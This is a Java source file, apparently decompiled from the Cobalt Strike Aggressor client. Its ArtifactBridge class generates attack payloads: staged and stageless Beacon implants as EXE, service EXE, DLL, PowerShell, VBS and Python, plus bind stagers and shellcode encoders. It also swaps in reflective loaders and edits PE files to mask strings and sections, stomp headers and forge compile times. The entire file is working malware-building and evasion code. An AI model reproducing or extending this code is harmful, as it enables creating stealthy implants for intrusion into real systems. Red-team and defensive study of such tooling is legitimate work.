package aggressor.bridges;

import aggressor.AggressorClient;
import aggressor.DataUtils;
import aggressor.TeamServerProps;
import common.*;
import cortana.Cortana;
import encoders.Transforms;
import pe.*;
import sleep.bridges.BridgeUtilities;
import sleep.bridges.SleepClosure;
import sleep.interfaces.Function;
import sleep.interfaces.Loadable;
import sleep.interfaces.Predicate;
import sleep.runtime.Scalar;
import sleep.runtime.ScriptInstance;
import sleep.runtime.SleepUtils;

import java.util.Map;
import java.util.Stack;

public class ArtifactBridge implements Function, Loadable, Predicate {
    protected AggressorClient client;

    public ArtifactBridge(AggressorClient var1) {
        this.client = var1;
    }

    public void scriptLoaded(ScriptInstance var1) {
        Cortana.put(var1, "&artifact_sign", this);
        Cortana.put(var1, "&transform", this);
        Cortana.put(var1, "&transform_vbs", this);
        Cortana.put(var1, "&encode", this);
        Cortana.put(var1, "&str_chunk", this);
        Cortana.put(var1, "&artifact_payload", this);
        Cortana.put(var1, "&artifact_stager", this);
        Cortana.put(var1, "&artifact_general", this);
        Cortana.put(var1, "&payload", this);
        Cortana.put(var1, "&payload_local", this);
        Cortana.put(var1, "&stager", this);
        Cortana.put(var1, "&stager_bind_tcp", this);
        Cortana.put(var1, "&stager_bind_pipe", this);
        DevLog.log(DevLog.STORY.CS0217, this.getClass(), "scriptLoaded", "define reflective loader methods");
        Cortana.put(var1, "&extract_reflective_loader", this);
        Cortana.put(var1, "&setup_reflective_loader", this);
        DevLog.log(DevLog.STORY.CS0218, this.getClass(), "scriptLoaded", "define dll support APIs");
        Cortana.put(var1, "&pedump", this);
        Cortana.put(var1, "&pe_mask", this);
        Cortana.put(var1, "&pe_mask_section", this);
        Cortana.put(var1, "&pe_mask_string", this);
        Cortana.put(var1, "&pe_patch_code", this);
        Cortana.put(var1, "&pe_set_string", this);
        Cortana.put(var1, "&pe_set_stringz", this);
        Cortana.put(var1, "&pe_set_long", this);
        Cortana.put(var1, "&pe_set_short", this);
        Cortana.put(var1, "&pe_set_value_at", this);
        Cortana.put(var1, "&pe_stomp", this);
        Cortana.put(var1, "&pe_insert_rich_header", this);
        Cortana.put(var1, "&pe_remove_rich_header", this);
        Cortana.put(var1, "&pe_set_export_name", this);
        Cortana.put(var1, "&pe_set_checksum", this);
        Cortana.put(var1, "&pe_update_checksum", this);
        Cortana.put(var1, "&pe_set_compile_time_with_long", this);
        Cortana.put(var1, "&pe_set_compile_time_with_string", this);
        Cortana.put(var1, "&bof_extract", this);
        Cortana.put(var1, "&payload_bootstrap_hint", this);
        Cortana.put(var1, "&artifact", this);
        Cortana.put(var1, "&artifact_stageless", this);
        Cortana.put(var1, "&shellcode", this);
        Cortana.put(var1, "&powershell", this);
        var1.getScriptEnvironment().getEnvironment().put("-hasbootstraphint", this);
    }

    public boolean decide(String var1, ScriptInstance var2, Stack var3) {
        byte[] var4 = CommonUtils.toBytes(BridgeUtilities.getString(var3, ""));
        if ("-hasbootstraphint".equals(var1)) {
            if (!DataUtils.getProfile(this.client.getData()).option(".stage.smartinject")) {
                return false;
            } else {
                return BeaconLoader.hasLoaderHintX(var4, "x86") || BeaconLoader.hasLoaderHintX(var4, "x64");
            }
        } else {
            return false;
        }
    }

    public void scriptUnloaded(ScriptInstance var1) {
    }

    public byte[] toArtifact(byte[] var1, String var2, String var3) {
        byte[] var4 = new byte[0];
        if ("x64".equals(var2)) {
            if ("exe".equals(var3)) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact64.exe");
            } else if ("svcexe".equals(var3)) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact64svc.exe");
            } else if ("dll".equals(var3)) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact64.x64.dll");
            } else if ("dllx64".equals(var3)) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact64.x64.dll");
            } else if ("powershell".equals(var3)) {
                var4 = (new ResourceUtils(this.client)).buildPowerShell(var1, true);
            } else if ("python".equals(var3)) {
                var4 = (new ResourceUtils(this.client)).buildPython(new byte[0], var1);
            } else if ("raw".equals(var3)) {
                var4 = var1;
            } else if ("vbscript".equals(var3)) {
                throw new RuntimeException("The VBS output is only compatible with x86 stagers (for now)");
            }
        } else {
            if (!"x86".equals(var2)) {
                throw new RuntimeException("Invalid arch valid '" + var2 + "'");
            }

            if ("exe".equals(var3)) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact32.exe");
            } else if ("svcexe".equals(var3)) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact32svc.exe");
            } else if ("dll".equals(var3)) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact32.dll");
            } else {
                if ("dllx64".equals(var3)) {
                    throw new RuntimeException("Can not generate an x64 dll for an x86 stager. Try dll");
                }

                if ("powershell".equals(var3)) {
                    var4 = (new ResourceUtils(this.client)).buildPowerShell(var1, false);
                } else if ("python".equals(var3)) {
                    var4 = (new ResourceUtils(this.client)).buildPython(var1, new byte[0]);
                } else if ("raw".equals(var3)) {
                    var4 = var1;
                } else {
                    if (!"vbscript".equals(var3)) {
                        throw new RuntimeException("Unrecognized artifact type: '" + var3 + "'");
                    }

                    var4 = (new MutantResourceUtils(this.client)).buildVBS(var1);
                }
            }
        }

        return var4;
    }

    public byte[] toStagelessArtifact(byte[] var1, String var2, String var3) {
        byte[] var4 = new byte[0];
        if ("x64".equals(var2)) {
            if (var3.equals("exe")) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact64big.exe");
            } else if (var3.equals("svcexe")) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact64svcbig.exe");
            } else if (var3.equals("dll")) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact64big.x64.dll");
            } else if (var3.equals("dllx64")) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact64big.x64.dll");
            } else if (var3.equals("powershell")) {
                var4 = (new ResourceUtils(this.client)).buildPowerShell(var1, true);
            } else if (var3.equals("python")) {
                var4 = (new ResourceUtils(this.client)).buildPython(new byte[0], var1);
            } else {
                if (!var3.equals("raw")) {
                    throw new RuntimeException("Unrecognized artifact type: '" + var3 + "'");
                }

                var4 = var1;
            }
        } else {
            if (!"x86".equals(var2)) {
                throw new RuntimeException("Invalid arch valid '" + var2 + "'");
            }

            if (var3.equals("exe")) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact32big.exe");
            } else if (var3.equals("svcexe")) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact32svcbig.exe");
            } else if (var3.equals("dll")) {
                var4 = (new ArtifactUtils(this.client)).patchArtifact(var1, "artifact32big.dll");
            } else {
                if (var3.equals("dllx64")) {
                    throw new RuntimeException("Can't generate x64 DLL for x86 payload stage.");
                }

                if (var3.equals("powershell")) {
                    var4 = (new ResourceUtils(this.client)).buildPowerShell(var1);
                } else if (var3.equals("python")) {
                    var4 = (new ResourceUtils(this.client)).buildPython(var1, new byte[0]);
                } else {
                    if (!var3.equals("raw")) {
                        throw new RuntimeException("Unrecognized artifact type: '" + var3 + "'");
                    }

                    var4 = var1;
                }
            }
        }

        return var4;
    }

    public Scalar evaluate(String func, ScriptInstance scriptInstance, Stack stack) {
        byte[] var4;
        if ("&artifact_sign".equals(func)) {
            var4 = CommonUtils.toBytes(BridgeUtilities.getString(stack, ""));
            return SleepUtils.getScalar(DataUtils.getSigner(this.client.getData()).sign(var4));
        } else {
            final String var5;
            final String var18;
            final String var26;
            final String var32;
            if ("&artifact_stageless".equals(func)) {
                var18 = BridgeUtilities.getString(stack, "");
                var5 = BridgeUtilities.getString(stack, "");
                var26 = BridgeUtilities.getString(stack, "x86");
                var32 = BridgeUtilities.getString(stack, "");
                final SleepClosure var37 = BridgeUtilities.getFunction(stack, scriptInstance);
                this.client.getConnection().call("aggressor.ping", CommonUtils.args(var18), new Callback() {
                    public void result(String var1, Object var2) {
                        ScListener scListener = ListenerUtils.getListener(ArtifactBridge.this.client, var18);
                        scListener.setProxyString(var32);
                        DevLog.log(DevLog.STORY.CS0215_TEST_EXPORT, this.getClass(), "evaluate.result {&artifact_stageless}", "001");
                        byte[] var4 = scListener.export(ArtifactBridge.this.client, var26);
                        byte[] var5x = ArtifactBridge.this.toStagelessArtifact(var4, var26, var5);
                        Stack var6 = new Stack();
                        var6.push(SleepUtils.getScalar(var5x));
                        SleepUtils.runCode(var37, "&artifact_stageless", null, var6);
                    }
                });
            } else {
                byte[] var8;
                ScListener var30;
                byte[] var34;
                if ("&artifact_payload".equals(func)) {
                    var18 = BridgeUtilities.getString(stack, "");
                    var5 = BridgeUtilities.getString(stack, "");
                    var26 = BridgeUtilities.getString(stack, "x86");
                    var30 = ListenerUtils.getListener(this.client, var18);
                    if (var30 == null) {
                        throw new RuntimeException("No listener '" + var18 + "'");
                    }

                    DevLog.log(DevLog.STORY.CS0215_TEST_EXPORT, this.getClass(), "evaluate {&artifact_payload}", "002");
                    var8 = var30.export(this.client, var26);
                    var34 = this.toStagelessArtifact(var8, var26, var5);
                    return SleepUtils.getScalar(var34);
                }

                if ("&artifact_general".equals(func)) {
                    var4 = CommonUtils.toBytes(BridgeUtilities.getString(stack, ""));
                    var5 = BridgeUtilities.getString(stack, "");
                    var26 = BridgeUtilities.getString(stack, "x86");
                    if (var4.length < 1024) {
                        return SleepUtils.getScalar(this.toArtifact(var4, var26, var5));
                    }

                    return SleepUtils.getScalar(this.toStagelessArtifact(var4, var26, var5));
                }

                if ("&artifact_stager".equals(func)) {
                    var18 = BridgeUtilities.getString(stack, "");
                    var5 = BridgeUtilities.getString(stack, "");
                    var26 = BridgeUtilities.getString(stack, "x86");
                    var30 = ListenerUtils.getListener(this.client, var18);
                    if (var30 == null) {
                        throw new RuntimeException("No listener '" + var18 + "'");
                    }

                    return SleepUtils.getScalar(this.toArtifact(var30.getPayloadStager(var26), var26, var5));
                }

                ScListener var31;
                if ("&stager".equals(func)) {
                    var18 = BridgeUtilities.getString(stack, "");
                    var5 = BridgeUtilities.getString(stack, "x86");
                    var31 = ListenerUtils.getListener(this.client, var18);
                    if (var31 == null) {
                        throw new RuntimeException("No listener '" + var18 + "'");
                    }

                    return SleepUtils.getScalar(var31.getPayloadStager(var5));
                }

                if ("&stager_bind_tcp".equals(func)) {
                    var18 = BridgeUtilities.getString(stack, "");
                    var5 = BridgeUtilities.getString(stack, "x86");
                    int var36 = BridgeUtilities.getInt(stack, CommonUtils.randomPort());
                    var30 = ListenerUtils.getListener(this.client, var18);
                    return SleepUtils.getScalar(var30.getPayloadStagerLocal(var36, "x86"));
                }

                if ("&stager_bind_pipe".equals(func)) {
                    var18 = BridgeUtilities.getString(stack, "");
                    var5 = BridgeUtilities.getString(stack, "x86");
                    var31 = ListenerUtils.getListener(this.client, var18);
                    var32 = var31.getConfig().getStagerPipe();
                    if ("x86".equals(var5)) {
                        return SleepUtils.getScalar(var31.getPayloadStagerPipe(var32, "x86"));
                    }

                    throw new RuntimeException("x86 is the only arch option available with &stager_remote");
                }

                if ("&payload".equals(func)) {
                    var18 = BridgeUtilities.getString(stack, "");
                    var5 = BridgeUtilities.getString(stack, "x86");
                    var31 = ListenerUtils.getListener(this.client, var18);
                    var32 = BridgeUtilities.getString(stack, "process");
                    if (var31 == null) {
                        throw new RuntimeException("No listener '" + var18 + "'");
                    }

                    if ("process".equals(var32)) {
                        DevLog.log(DevLog.STORY.CS0215_TEST_EXPORT, this.getClass(), "evaluate {&payload : process}", "003");
                        return SleepUtils.getScalar(var31.export(this.client, var5));
                    }

                    if ("thread".equals(var32)) {
                        DevLog.log(DevLog.STORY.CS0215_TEST_EXPORT, this.getClass(), "evaluate {&payload : thread}", "004");
                        return SleepUtils.getScalar(var31.export(this.client, var5, 1));
                    }

                    throw new RuntimeException("'" + var32 + "' is not a valid exit argument");
                }

                if ("&payload_local".equals(func)) {
                    var18 = BridgeUtilities.getString(stack, "");
                    var5 = BridgeUtilities.getString(stack, "");
                    var26 = BridgeUtilities.getString(stack, "x86");
                    ScListener scListener = ListenerUtils.getListener(this.client, var5);
                    String var35 = BridgeUtilities.getString(stack, "process");
                    if (scListener == null) {
                        throw new RuntimeException("No listener '" + var5 + "'");
                    } else if ("process".equals(var35)) {
                        DevLog.log(DevLog.STORY.CS0215_TEST_EXPORTLOCAL, this.getClass(), "evaluate {&payload_local : process}", "001");
                        return SleepUtils.getScalar(scListener.exportLocal(this.client, var18, var26));
                    } else if ("thread".equals(var35)) {
                        DevLog.log(DevLog.STORY.CS0215_TEST_EXPORTLOCAL, this.getClass(), "evaluate {&payload_local : thread}", "002");
                        return SleepUtils.getScalar(scListener.exportLocal(this.client, var18, var26, 1));
                    } else {
                        throw new RuntimeException("'" + var35 + "' is not a valid exit argument");
                    }
                }

                if ("&artifact".equals(func)) {
                    var18 = BridgeUtilities.getString(stack, "");
                    var5 = BridgeUtilities.getString(stack, "");
                    Scalar var29 = BridgeUtilities.getScalar(stack);
                    var32 = BridgeUtilities.getString(stack, "x86");
                    ScListener var33 = ListenerUtils.getListener(this.client, var18);
                    return SleepUtils.getScalar(this.toArtifact(var33.getPayloadStager(var32), var32, var5));
                }

                Scalar var27;
                if ("&shellcode".equals(func)) {
                    var18 = BridgeUtilities.getString(stack, "");
                    var27 = BridgeUtilities.getScalar(stack);
                    var26 = BridgeUtilities.getString(stack, "x86");
                    var30 = ListenerUtils.getListener(this.client, var18);
                    if ("x64".equals(var26)) {
                        var8 = var30.getPayloadStager("x64");
                        return SleepUtils.getScalar(var8);
                    }

                    var8 = var30.getPayloadStager("x86");
                    return SleepUtils.getScalar(var8);
                }

                if ("&powershell".equals(func)) {
                    var18 = BridgeUtilities.getString(stack, "");
                    var27 = BridgeUtilities.getScalar(stack);
                    var26 = BridgeUtilities.getString(stack, "x86");
                    var30 = ListenerUtils.getListener(this.client, var18);
                    if ("x64".equals(var26)) {
                        var8 = var30.getPayloadStager("x64");
                        var34 = (new PowerShellUtils(this.client)).buildPowerShellCommand(var8, true);
                        return SleepUtils.getScalar(CommonUtils.bString(var34));
                    }

                    var8 = var30.getPayloadStager("x86");
                    var34 = (new PowerShellUtils(this.client)).buildPowerShellCommand(var8);
                    return SleepUtils.getScalar(CommonUtils.bString(var34));
                }

                if ("&encode".equals(func)) {
                    var4 = CommonUtils.toBytes(BridgeUtilities.getString(stack, ""));
                    var5 = BridgeUtilities.getString(stack, "");
                    var26 = BridgeUtilities.getString(stack, "x86");
                    if (License.isTrial()) {
                        return SleepUtils.getScalar(var4);
                    }

                    if ("xor".equals(var5)) {
                        return SleepUtils.getScalar(ArtifactUtils._XorEncode(var4, var26));
                    }

                    if ("alpha".equals(var5) && "x86".equals(var26)) {
                        byte[] var28 = new byte[]{-21, 3, 95, -1, -25, -24, -8, -1, -1, -1};
                        return SleepUtils.getScalar(CommonUtils.join(var28, CommonUtils.toBytes(ArtifactUtils._AlphaEncode(var4))));
                    }

                    throw new IllegalArgumentException("No encoder '" + var5 + "' for " + var26);
                }

                int var21;
                if ("&str_chunk".equals(func)) {
                    var18 = BridgeUtilities.getString(stack, "");
                    var21 = BridgeUtilities.getInt(stack, 100);
                    return SleepUtils.getArrayWrapper(ArtifactUtils.toChunk(var18, var21));
                }

                if ("&transform".equals(func)) {
                    var4 = CommonUtils.toBytes(BridgeUtilities.getString(stack, ""));
                    var5 = BridgeUtilities.getString(stack, "");
                    if ("array".equals(var5)) {
                        return SleepUtils.getScalar(Transforms.toArray(var4));
                    }

                    if ("escape-hex".equals(var5)) {
                        return SleepUtils.getScalar(Transforms.toVeil(var4));
                    }

                    if ("hex".equals(var5)) {
                        return SleepUtils.getScalar(ArtifactUtils.toHex(var4));
                    }

                    if ("powershell-base64".equals(var5)) {
                        return SleepUtils.getScalar(CommonUtils.Base64PowerShell(CommonUtils.bString(var4)));
                    }

                    if ("vba".equals(var5)) {
                        return SleepUtils.getScalar(Transforms.toVBA(var4));
                    }

                    if ("vbs".equals(var5)) {
                        return SleepUtils.getScalar(ArtifactUtils.toVBS(var4));
                    }

                    if ("veil".equals(var5)) {
                        return SleepUtils.getScalar(Transforms.toVeil(var4));
                    }

                    throw new IllegalArgumentException("Type '" + var5 + "' is unknown");
                }

                if ("&transform_vbs".equals(func)) {
                    var4 = CommonUtils.toBytes(BridgeUtilities.getString(stack, ""));
                    var21 = BridgeUtilities.getInt(stack, 8);
                    return SleepUtils.getScalar(ArtifactUtils.toVBS(var4, var21));
                }

                if ("&payload_bootstrap_hint".equals(func)) {
                    var4 = CommonUtils.toBytes(BridgeUtilities.getString(stack, ""));
                    var5 = BridgeUtilities.getString(stack, "");
                    if (!DataUtils.getProfile(this.client.getData()).option(".stage.smartinject")) {
                        throw new RuntimeException(".stage.smartinject in your profile is false. Call -hasbootstraphint to determine if it's profile-appropriate to use these hints.");
                    }

                    if (BeaconLoader.hasLoaderHintX(var4, "x64")) {
                        return SleepUtils.getScalar(BeaconLoader.getLoaderHint(var4, "x64", var5));
                    }

                    if (BeaconLoader.hasLoaderHintX(var4, "x86")) {
                        return SleepUtils.getScalar(BeaconLoader.getLoaderHint(var4, "x86", var5));
                    }

                    throw new RuntimeException("No loader hint in payload blob");
                }

                if ("&extract_reflective_loader".equals(func)) {
                    var18 = "evaluate [&extract_reflective_loader]";
                    DevLog.log(DevLog.STORY.CS0217, this.getClass(), var18, "Processing Extract Reflective Loader.");

                    byte[] bytes = CommonUtils.toBytes(BridgeUtilities.getString(stack, ""));

                    DevLog.log(DevLog.STORY.CS0217, this.getClass(), var18, "binBlob Length: " + bytes.length);

                    OBJExecutableSimple objExecutableSimple = new OBJExecutableSimple(bytes);
                    objExecutableSimple.parse();
                    objExecutableSimple.processRelocations();
                    if (objExecutableSimple.hasErrors()) {
                        throw new RuntimeException("Can't parse rDLL loader file:\n" + objExecutableSimple.getErrors());
                    }

                    DevLog.log(DevLog.STORY.CS0217, this.getClass(), var18, "Returning extracted reflective loader");
                    return SleepUtils.getScalar(objExecutableSimple.getCode());
                }

                if ("&setup_reflective_loader".equals(func)) {
                    String step = "evaluate [&setup_reflective_loader]";
                    DevLog.log(DevLog.STORY.CS0217, this.getClass(), step, "Processing Setup Reflective Loader.");
                    byte[] rawBeaconDll = CommonUtils.toBytes(BridgeUtilities.getString(stack, ""));
                    byte[] udrl = CommonUtils.toBytes(BridgeUtilities.getString(stack, ""));

                    long checksum = 0L;
                    if (DevLog.isEnabled()) {
                        checksum = DevLog.checksumByteArray(rawBeaconDll);
                    }

                    PEParser peParser = PEParser.load(rawBeaconDll);
                    ReflectiveLoaderInfo reflectiveLoaderInfo = ReflectiveDLL.getReflectiveLoaderInfo(peParser, rawBeaconDll);

                    String log = "Updating Reflective Loader at Offset: " + reflectiveLoaderInfo.offset + " Real Offset: " + reflectiveLoaderInfo.realOffset + " Available Space: " + reflectiveLoaderInfo.length + " Loader Length: " + udrl.length;
                    DevLog.log(DevLog.STORY.CS0541, this.getClass(), step, log);

                    if (reflectiveLoaderInfo.length == 5120) {
                        CommonUtils.print_info("Available space for the reflective loader: 5K");
                    } else if (reflectiveLoaderInfo.length == 51200) {
                        CommonUtils.print_info("Available space for the reflective loader: 50K");
                    } else if (reflectiveLoaderInfo.length == 102400) {
                        CommonUtils.print_info("Available space for the reflective loader: 100K");
                    } else if (reflectiveLoaderInfo.length == 1024000) {
                        CommonUtils.print_info("Available space for the reflective loader: 1000K");
                    } else {
                        CommonUtils.print_warn("We found an undefined available reflective loader space: " + reflectiveLoaderInfo.length);
                    }

                    if (udrl.length > reflectiveLoaderInfo.totalLength) {
                        log = "Reflective DLL Content length (" + udrl.length + ") exceeds available space (" + reflectiveLoaderInfo.totalLength + ").";
                        CommonUtils.print_error(log);
                        throw new IllegalArgumentException(log);
                    }

                    byte[] newLoader = new byte[reflectiveLoaderInfo.totalLength];
                    for (int i = 0; i < newLoader.length; ++i) {
                        newLoader[i] = udrl[i % udrl.length];
                    }

                    ReflectiveDLL.setReflectiveLoader(peParser, rawBeaconDll, newLoader, reflectiveLoaderInfo);
                    int reflectiveLoaderOffset = ReflectiveDLL.findReflectiveLoader(peParser);

                    byte[] newDOSHeader;
                    if (peParser.is64()) {
                        newDOSHeader = BeaconLoader.getDOSHeaderPatchX64(CommonUtils.toBytes("MZAR"), reflectiveLoaderOffset);
                    } else {
                        newDOSHeader = BeaconLoader.getDOSHeaderPatchX86(CommonUtils.toBytes("MZRE"), reflectiveLoaderOffset);
                    }

                    CommonUtils.memcpy(rawBeaconDll, newDOSHeader, newDOSHeader.length);
                    DevLog.log(DevLog.STORY.CS0217, this.getClass(), step, "Returning DLL updated with Reflective Loader.");
                    if (DevLog.isEnabled()) {
                        long newChecksum = DevLog.checksumByteArray(rawBeaconDll);
                        DevLog.log(DevLog.STORY.CS0217, this.getClass(), step, "Original Checksum: " + checksum + " New Checksum: " + newChecksum);
                    }

                    return SleepUtils.getScalar(rawBeaconDll);
                }

                byte[] var19;
                if ("&pedump".equals(func)) {
                    var18 = "evaluate [&pedump]";
                    DevLog.log(DevLog.STORY.CS0218, this.getClass(), var18, "Processing PE Dump.");
                    var19 = CommonUtils.toBytes(BridgeUtilities.getString(stack, ""));
                    if (DevLog.isEnabled()) {
                        long var20 = DevLog.checksumByteArray(var19);
                        DevLog.log(DevLog.STORY.CS0218, this.getClass(), var18, "DLL Length: " + var19.length + " DLL Checksum: " + var20);
                    }

                    PEParser var22;
                    try {
                        var22 = PEParser.load(var19);
                    } catch (Exception var17) {
                        throw new RuntimeException("Error loading dll into parser.", var17);
                    }

                    Map var7 = PEParser.dumpToDictionary(var22);
                    return CommonUtils.convertAll(var7);
                }

                if ("&pe_mask".equals(func) || "&pe_mask_section".equals(func) || "&pe_mask_string".equals(func) || "&pe_patch_code".equals(func) || "&pe_set_string".equals(func) || "&pe_set_stringz".equals(func) || "&pe_set_long".equals(func) || "&pe_set_short".equals(func) || "&pe_set_value_at".equals(func) || "&pe_stomp".equals(func) || "&pe_insert_rich_header".equals(func) || "&pe_remove_rich_header".equals(func) || "&pe_set_export_name".equals(func) || "&pe_set_checksum".equals(func) || "&pe_update_checksum".equals(func) || "&pe_set_compile_time_with_long".equals(func) || "&pe_set_compile_time_with_string".equals(func)) {
                    return this.A(func, stack);
                }

                if ("&bof_extract".equals(func)) {
                    byte[] data = CommonUtils.toBytes(BridgeUtilities.getString(stack, ""));
                    String entrypoint = "not_used";
                    if (data.length > 0) {
                        OBJExecutable objExecutable = new OBJExecutable(data, entrypoint);
                        objExecutable.parse();
                        if (objExecutable.hasErrors()) {
                            throw new RuntimeException("Can't parse bof file:\n" + objExecutable.getErrors());
                        }

                        return SleepUtils.getScalar(objExecutable.getCode());
                    }

                    throw new RuntimeException("An empty bof file was passed in");
                }
            }

            return SleepUtils.getEmptyScalar();
        }
    }

    private Scalar A(String var1, Stack var2) {
        String var3 = "peEditFunction [" + var1 + "]";
        DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "Processing PE Function.");
        byte[] var4 = CommonUtils.toBytes(BridgeUtilities.getString(var2, ""));
        if (DevLog.isEnabled()) {
            long var5 = DevLog.checksumByteArray(var4);
            DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "DLL Length: " + var4.length + " DLL Checksum: " + var5);
        }

        PEEditor var11 = new PEEditor(var4);
        if ("true".equalsIgnoreCase(TeamServerProps.getPropsFile().getString("logging.PEEditor_ArtifactBridge", "false"))) {
            var11.setLogActions(true);
        }

        byte var7 = -1;
        switch (var1.hashCode()) {
            case -2087919840:
                if (var1.equals("&pe_mask_string")) {
                    var7 = 2;
                }
                break;
            case -1420399096:
                if (var1.equals("&pe_set_stringz")) {
                    var7 = 5;
                }
                break;
            case -1340800860:
                if (var1.equals("&pe_set_checksum")) {
                    var7 = 13;
                }
                break;
            case -1187750363:
                if (var1.equals("&pe_set_compile_time_with_string")) {
                    var7 = 16;
                }
                break;
            case -743972426:
                if (var1.equals("&pe_mask_section")) {
                    var7 = 1;
                }
                break;
            case -461461326:
                if (var1.equals("&pe_set_string")) {
                    var7 = 4;
                }
                break;
            case -87997387:
                if (var1.equals("&pe_set_export_name")) {
                    var7 = 12;
                }
                break;
            case -64432211:
                if (var1.equals("&pe_stomp")) {
                    var7 = 9;
                }
                break;
            case 7094818:
                if (var1.equals("&pe_set_value_at")) {
                    var7 = 8;
                }
                break;
            case 7908921:
                if (var1.equals("&pe_remove_rich_header")) {
                    var7 = 11;
                }
                break;
            case 52937565:
                if (var1.equals("&pe_set_long")) {
                    var7 = 6;
                }
                break;
            case 643813614:
                if (var1.equals("&pe_insert_rich_header")) {
                    var7 = 10;
                }
                break;
            case 1085047637:
                if (var1.equals("&pe_update_checksum")) {
                    var7 = 14;
                }
                break;
            case 1106103312:
                if (var1.equals("&pe_mask")) {
                    var7 = 0;
                }
                break;
            case 1285699984:
                if (var1.equals("&pe_set_compile_time_with_long")) {
                    var7 = 15;
                }
                break;
            case 1647322043:
                if (var1.equals("&pe_set_short")) {
                    var7 = 7;
                }
                break;
            case 1983221160:
                if (var1.equals("&pe_patch_code")) {
                    var7 = 3;
                }
        }

        String var8;
        long var9;
        long var12;
        int var13;
        byte[] var14;
        byte[] var16;
        byte var17;
        switch (var7) {
            case 0:
                var13 = BridgeUtilities.getInt(var2);
                int var18 = BridgeUtilities.getInt(var2);
                byte var10 = (byte) BridgeUtilities.getInt(var2);
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> Start=" + var13 + " Length=" + var18 + " MaskKey=" + var10);
                var11.mask(var13, var18, var10);
                break;
            case 1:
                var8 = BridgeUtilities.getString(var2, "");
                var17 = (byte) BridgeUtilities.getInt(var2);
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> SectionName=" + var8 + " MaskKey=" + var17);
                var11.maskSection(var8, var17);
                break;
            case 2:
                var13 = BridgeUtilities.getInt(var2);
                var17 = (byte) BridgeUtilities.getInt(var2);
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> Location=" + var13 + " MaskKey=" + var17);
                var11.maskString(var13, var17);
                break;
            case 3:
                var14 = CommonUtils.toBytes(BridgeUtilities.getString(var2, ""));
                var16 = CommonUtils.toBytes(BridgeUtilities.getString(var2, ""));
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> findme=" + CommonUtils.toHexString(var14) + " replaceme=" + CommonUtils.toHexString(var16));
                var11.patchCode(var14, var16);
                break;
            case 4:
                var13 = BridgeUtilities.getInt(var2);
                var16 = CommonUtils.toBytes(BridgeUtilities.getString(var2, ""));
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> Offset=" + var13 + " Value=" + CommonUtils.bString(var16));
                var11.setString(var13, var16);
                break;
            case 5:
                var13 = BridgeUtilities.getInt(var2);
                String var15 = BridgeUtilities.getString(var2, "");
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> Offset=" + var13 + " Value=" + var15);
                var11.setStringZ(var13, var15);
                break;
            case 6:
                var13 = BridgeUtilities.getInt(var2);
                var9 = BridgeUtilities.getLong(var2);
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> Offset=" + var13 + " Value=" + var9);
                var11.setLong(var13, var9);
                break;
            case 7:
                var13 = BridgeUtilities.getInt(var2);
                var9 = BridgeUtilities.getLong(var2);
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> Offset=" + var13 + " Value=" + var9);
                var11.setShort(var13, var9);
                break;
            case 8:
                var8 = BridgeUtilities.getString(var2, "");
                var9 = BridgeUtilities.getLong(var2);
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> Name=" + var8 + " Value=" + var9);
                var11.setValueAt(var8, var9);
                break;
            case 9:
                var13 = BridgeUtilities.getInt(var2);
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> Location=" + var13);
                var11.stomp(var13);
                break;
            case 10:
                var14 = CommonUtils.toBytes(BridgeUtilities.getString(var2, ""));
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, " RichHeader=" + CommonUtils.toHexString(var14));
                var11.insertRichHeader(var14);
                break;
            case 11:
                var13 = BridgeUtilities.getInt(var2);
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, ">");
                var11.removeRichHeader();
                break;
            case 12:
                var8 = BridgeUtilities.getString(var2, "");
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> ExportName=" + var8);
                var11.setExportName(var8);
                break;
            case 13:
                var12 = BridgeUtilities.getLong(var2);
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> Checksum=" + var12);
                var11.setChecksum(var12);
                break;
            case 14:
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, ">");
                var11.updateChecksum();
                break;
            case 15:
                var12 = BridgeUtilities.getLong(var2);
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> Date[seconds since 1969]=" + var12);
                var11.setCompileTime(var12);
                break;
            case 16:
                var8 = BridgeUtilities.getString(var2, "");
                DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "> Date=" + var8);
                var11.setCompileTime(var8);
                break;
            default:
                CommonUtils.print_warn("Undefined PE edit function name: " + var1);
        }

        byte[] var6 = var11.getImage();
        if (DevLog.isEnabled()) {
            long var19 = DevLog.checksumByteArray(var6);
            DevLog.log(DevLog.STORY.CS0218, this.getClass(), var3, "New DLL Length: " + var6.length + " New DLL Checksum: " + var19);
        }

        return SleepUtils.getScalar(var6);
    }
}
